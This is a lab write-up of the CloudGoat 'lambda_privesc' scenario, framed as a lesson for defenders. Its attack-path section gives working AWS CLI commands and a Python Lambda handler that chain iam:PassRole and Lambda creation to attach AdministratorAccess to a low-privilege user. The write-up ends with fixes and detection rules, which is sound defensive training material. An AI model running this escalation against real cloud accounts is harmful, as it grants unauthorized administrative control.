# CloudGoat: lambda_privesc

**Lesson for defenders:** `iam:PassRole` plus the ability to create and run a compute resource
is a privilege-escalation path. The attacker runs their own code as a more powerful role.

| | |
|---|---|
| Weakness | A user can assume a role that may pass a far more privileged role to a Lambda |
| ATT&CK | T1098 Account Manipulation, T1548 Abuse Elevation Control, T1078.004 Valid Cloud Accounts |
| Scenario | Rhino Security Labs CloudGoat `lambda_privesc` |
| Account | `harbourline-sandbox`, Sydney |
| Date | 25 December 2026 |

## Root cause

The user `chris` can assume `lambdaManager`, a role with full Lambda access and `iam:PassRole`.
A second role, `debug`, has `AdministratorAccess` and trusts the Lambda service. `lambdaManager`
can create a Lambda and pass `debug` to it as the execution role, so any code in that Lambda runs
with admin rights. There is no boundary on which role `lambdaManager` may pass.

## Mapping first

Reading chris's policy showed `sts:AssumeRole` and IAM read access; listing roles showed
`lambdaManager` (lambda:* + iam:PassRole) and `debug` (admin, assumable only by Lambda). The
pass-role link between them is the escalation.

## Attack path

As `chris`:

1. Assume `lambdaManager`:

   ```
   aws sts assume-role --role-arn <lambdaManager> --role-session-name cg
   ```

2. As `lambdaManager`, create a Lambda whose execution role is the admin `debug` role, with code
   that attaches admin to chris:

   ```python
   import boto3
   def handler(event, context):
       boto3.client("iam").attach_user_policy(
           UserName=event["user"],
           PolicyArn="arn:aws:iam::aws:policy/AdministratorAccess")
   ```

   ```
   aws lambda create-function --function-name cg-privesc --runtime python3.12 \
       --role <debug role> --handler lambda_function.handler --zip-file fileb://fn.zip
   ```

3. Invoke it, passing chris's user name:

   ```
   aws lambda invoke --function-name cg-privesc --payload '{"user":"chris-<id>"}' out.json
   ```

4. chris now has `AdministratorAccess` attached — full admin.

Cleanup: the function I created (not CloudGoat-managed) was deleted and the admin policy detached
from chris before teardown.

## Fix

- **Constrain `iam:PassRole`.** Never allow `PassRole` on `*`. Restrict it to specific, low-
  privilege roles, with a `iam:PassedToService` condition.
- **Do not leave an admin role assumable by a service** that a lower-privileged user can drive.
  The `debug` admin role should not exist, or should be tightly scoped.
- **Separate duties:** managing Lambda should not come with the ability to pass powerful roles.

## Detection

- `CreateFunction` or `UpdateFunctionConfiguration` that passes a high-privilege role, especially
  followed quickly by `Invoke`, is the signal.
- `AttachUserPolicy` with `AdministratorAccess` is already covered by my
  [Project 9](https://github.com/Mannraj5/Project-9-Cloud-Detection-Engineering) rule
  `aws_iam_user_created_or_admin_attached` — so the *end* of this chain already alerts.
- Project 9 rule `aws_lambda_function_created` ([PR #2](https://github.com/Mannraj5/Project-9-Cloud-Detection-Engineering/pull/2)), live-validated: alerts on `CreateFunction` by a non-automation principal.
